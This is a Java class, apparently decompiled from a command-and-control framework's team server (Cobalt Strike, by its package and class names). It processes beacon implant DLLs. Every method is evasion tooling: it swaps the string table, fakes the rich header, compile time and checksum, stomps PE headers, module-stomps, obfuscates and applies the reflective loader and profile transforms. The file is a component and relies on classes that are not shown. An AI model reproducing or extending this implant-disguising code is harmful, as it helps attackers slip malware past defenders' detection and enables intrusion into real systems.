package pe;

import aggressor.TeamServerProps;
import c2profile.Profile;
import c2profile.Program;
import c2profile.SmartBuffer;
import common.CommonUtils;
import common.ReflectiveDLL;
import common.ReflectiveLoaderInfo;

import java.util.Arrays;
import java.util.Iterator;

public class MalleablePE {
    Profile A;

    public MalleablePE(Profile var1) {
        this.A = var1;
    }

    public byte[] strings(byte[] var1) {
        String var2 = CommonUtils.bString(var1);
        int var3 = var2.indexOf("TTTTSSSSUUUUVVVVWWWWXXXXYYYYZZZZ");
        if (var3 == -1) {
            CommonUtils.print_error("new string table not found (MalleablePE)");
            return var1;
        } else {
            SmartBuffer var4 = this.A.getToString(".stage").copy();
            Iterator var5 = var4.iterator();

            while (var5.hasNext()) {
                String var6 = CommonUtils.bString((byte[]) var5.next()).trim();
                if (CommonUtils.isin(var6, var2)) {
                    var5.remove();
                }
            }

            byte[] var8 = CommonUtils.padg(var4.getBytes(), 4096);
            if (var8.length > 4096) {
                int var7 = var8.length;
                var8 = Arrays.copyOfRange(var8, 0, 4096);
                CommonUtils.print_warn("Truncated PE strings table to " + var8.length + " bytes from " + var7 + " bytes");
            }

            var2 = CommonUtils.replaceAt(var2, CommonUtils.bString(var8), var3);
            return CommonUtils.toBytes(var2);
        }
    }

    public byte[] process(byte[] dll, String arch) {
        PEParser peParser = PEParser.load(dll);
        ReflectiveLoaderInfo reflectiveLoaderInfo = ReflectiveDLL.getReflectiveLoaderInfo(peParser, dll);
        dll = this.pre_process(dll, arch);
        return this.post_process(dll, arch, reflectiveLoaderInfo);
    }

    public byte[] pre_process(byte[] dll, String arch) {
        dll = this.strings(dll);
        boolean var3 = this.A.option(".stage.userwx");
        int var4 = this.A.getInt(".stage.image_size_" + arch);
        String var5 = this.A.getString(".stage.compile_time");
        boolean var6 = this.A.option(".stage.obfuscate");
        String var7 = this.A.getString(".stage.name");
        int var8 = this.A.getInt(".stage.checksum");
        String var9 = this.A.getString(".stage.module_" + arch);
        boolean var10 = this.A.option(".stage.stomppe");
        String var11 = this.A.getString(".stage.rich_header");
        int var12 = this.A.getInt(".stage.entry_point");
        PEEditor peEditor = new PEEditor(dll);
        if ("true".equalsIgnoreCase(TeamServerProps.getPropsFile().getString("logging.PEEditor_MalleablePE", "false"))) {
            peEditor.setLogActions(true);
        }

        peEditor.checkAssertions();
        if (!"<DEFAULT>".equals(var11)) {
            peEditor.insertRichHeader(CommonUtils.toBytes(var11));
        }

        if (var10) {
            peEditor.stompPE();
        }

        if (var3) {
            peEditor.setRWXHint(var3);
        }

        if (!var5.equals("")) {
            peEditor.setCompileTime(var5);
        }

        if (var4 > 0) {
            peEditor.setImageSize(var4);
        }

        if (var8 > 0) {
            peEditor.setChecksum(var8);
        }

        if (!var7.equals("")) {
            peEditor.setExportName(var7);
        }

        if (var12 >= 0) {
            peEditor.setEntryPoint(var12);
        }

        peEditor.obfuscate(var6);
        if (!var9.equals("")) {
            peEditor.setModuleStomp(var9);
        }

        return peEditor.getImage();
    }

    public byte[] post_process(byte[] var1, String arch, ReflectiveLoaderInfo reflectiveLoaderInfo) {
        byte[] var4 = (new BeaconRDLL(this.A, arch)).process(var1, reflectiveLoaderInfo);
        String fileName;
        if ("x86".equals(arch)) {
            fileName = ".stage.transform-x86";
        } else if ("x64".equals(arch)) {
            fileName = ".stage.transform-x64";
        } else {
            fileName = "";
            var4 = new byte[0];
        }

        Program program = this.A.getProgram(fileName);
        return program == null ? var4 : program.transformData(var4);
    }
}
